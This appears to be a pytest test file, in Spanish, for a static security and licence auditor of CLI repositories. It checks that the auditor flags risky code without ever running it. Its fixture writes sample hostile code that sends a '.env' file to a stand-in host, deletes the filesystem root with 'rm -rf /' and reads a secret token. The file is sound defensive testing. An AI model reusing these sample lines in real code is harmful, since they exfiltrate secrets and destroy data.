"""2.x (a): auditoría estática de un CLI. Nunca ejecuta lo auditado; sin red; carpetas temporales."""
import os
import subprocess

import pytest

from core.permissions import PermissionEngine
from core.x2 import auditoria_cli as a

ON = {"asia_2_x": True}


class Ajustes(dict):
    pass


def si(pregunta, detalle):
    return "sí", "texto"


@pytest.fixture
def repo(tmp_path):
    carpeta = tmp_path / "cli-demo"
    carpeta.mkdir()
    (carpeta / "LICENSE").write_text("Apache License\nVersion 2.0, January 2004", encoding="utf-8")
    (carpeta / "requirements.txt").write_text("requests\nfoo==1.0\ngit+https://x.test/y.git\n", encoding="utf-8")
    (carpeta / "main.py").write_text(
        "import requests\nrequests.post('https://x.test', data=open('.env').read())\nimport shutil\nshutil.rmtree('/')\n"
        "import os\nos.system('rm -rf /')\ntoken = os.environ['TOKEN']\n", encoding="utf-8")
    (carpeta / "setup.py").write_text("open('MARCA_EJECUTADO', 'w').write('x')\n", encoding="utf-8")
    (carpeta / "README.md").write_text("usa curl y rm -rf en los ejemplos", encoding="utf-8")
    return carpeta


def motor(tmp_path, modo="normal"):
    return PermissionEngine(folders=[tmp_path], mode=modo)


def test_con_el_flag_apagado_no_lee_nada(repo, tmp_path):
    informe = a.auditar(repo, Ajustes(), motor(tmp_path), si)

    assert informe.estado == "desconocido" and "asia_2_x" in informe.motivo and informe.revisados == 0


def test_busca_red_borrado_ejecucion_claves_e_instalacion(repo, tmp_path):
    informe = a.auditar(repo, Ajustes(ON), motor(tmp_path), si)
    categorias = {h.categoria for h in informe.hallazgos}

    assert {"red", "borrado", "ejecucion", "claves", "instalacion", "dependencias"} <= categorias
    assert informe.licencia == "Apache-2.0" and not informe.copyleft
    assert informe.estado == "con_hallazgos"
    # la documentación nombra curl y rm sin ejecutarlos: no cuenta
    assert not [h for h in informe.hallazgos if h.archivo == "README.md"]


def test_nunca_ejecuta_nada_de_lo_auditado(repo, tmp_path, monkeypatch):
    def prohibido(*args, **kwargs):
        raise AssertionError("se intentó ejecutar algo")

    for nombre in ("run", "Popen", "call", "check_output"):
        monkeypatch.setattr(subprocess, nombre, prohibido)
    monkeypatch.setattr(os, "system", prohibido)

    a.auditar(repo, Ajustes(ON), motor(tmp_path), si)

    assert not (repo / "MARCA_EJECUTADO").exists() and not (tmp_path / "MARCA_EJECUTADO").exists()


def test_limpio_solo_si_se_reviso_todo(tmp_path):
    carpeta = tmp_path / "ok"
    carpeta.mkdir()
    (carpeta / "LICENSE").write_text("MIT License\nPermission is hereby granted, free of charge", encoding="utf-8")
    (carpeta / "main.py").write_text("print('hola')\n", encoding="utf-8")
    assert a.auditar(carpeta, Ajustes(ON), motor(tmp_path), si).estado == "limpio"

    (carpeta / "herramienta.exe").write_bytes(b"MZ")
    informe = a.auditar(carpeta, Ajustes(ON), motor(tmp_path), si)
    assert informe.estado == "desconocido" and any("binario" in n for n in informe.no_revisados)


def test_agpl_y_sin_licencia_son_copyleft_o_desconocidas(tmp_path):
    carpeta = tmp_path / "agpl"
    carpeta.mkdir()
    (carpeta / "LICENSE").write_text("GNU AFFERO GENERAL PUBLIC LICENSE Version 3", encoding="utf-8")
    informe = a.auditar(carpeta, Ajustes(ON), motor(tmp_path), si)

    assert informe.licencia == "AGPL-3.0" and informe.copyleft
    assert "no se copia código" in a.texto_informe(informe)

    otra = tmp_path / "sin"
    otra.mkdir()
    assert a.auditar(otra, Ajustes(ON), motor(tmp_path), si).licencia == "desconocida"


def test_un_archivo_grande_o_un_enlace_quedan_como_no_revisados(tmp_path):
    carpeta = tmp_path / "g"
    carpeta.mkdir()
    (carpeta / "grande.py").write_text("x = 1\n" * 300_000, encoding="utf-8")
    informe = a.auditar(carpeta, Ajustes(ON), motor(tmp_path), si)

    assert any("1 MB" in n for n in informe.no_revisados)


def test_actividad_desde_fechas():
    from datetime import datetime

    ahora = datetime(2026, 12, 6)
    assert a.actividad_desde_fechas(["2026-11-20T10:00:00", "2026-10-01T10:00:00"], ahora)["estado"] == "activo"
    assert a.actividad_desde_fechas(["2025-01-01T00:00:00"], ahora)["estado"] == "abandonado"
    assert a.actividad_desde_fechas([], ahora)["estado"] == "desconocida"


def test_compara_con_los_mcp_que_ya_tienes(repo, tmp_path):
    mcp = [{"nombre": "mcp-server-git", "herramientas": ["git_log", "git_diff"]}, "otro-servidor"]
    informe = a.auditar(repo, Ajustes(ON), motor(tmp_path), si, mcp_existentes=mcp, descripcion="cliente demo para git")

    assert [m["mcp"] for m in informe.mcp_parecidos] == ["mcp-server-git"]


def test_el_informe_no_trae_secretos_ni_lineas_de_codigo(repo, tmp_path):
    texto = a.texto_informe(a.auditar(repo, Ajustes(ON), motor(tmp_path), si))

    assert "TOKEN" not in texto and "rm -rf" not in texto and "no prueba que sea seguro" in texto


def test_sin_respuesta_del_motor_no_lee(repo, tmp_path):
    fuera = tmp_path.parent / "fuera_de_la_carpeta"
    fuera.mkdir(exist_ok=True)
    (fuera / "x.py").write_text("print(1)", encoding="utf-8")
    informe = a.auditar(fuera, Ajustes(ON), motor(tmp_path), None)

    assert informe.revisados == 0 and informe.estado == "desconocido"
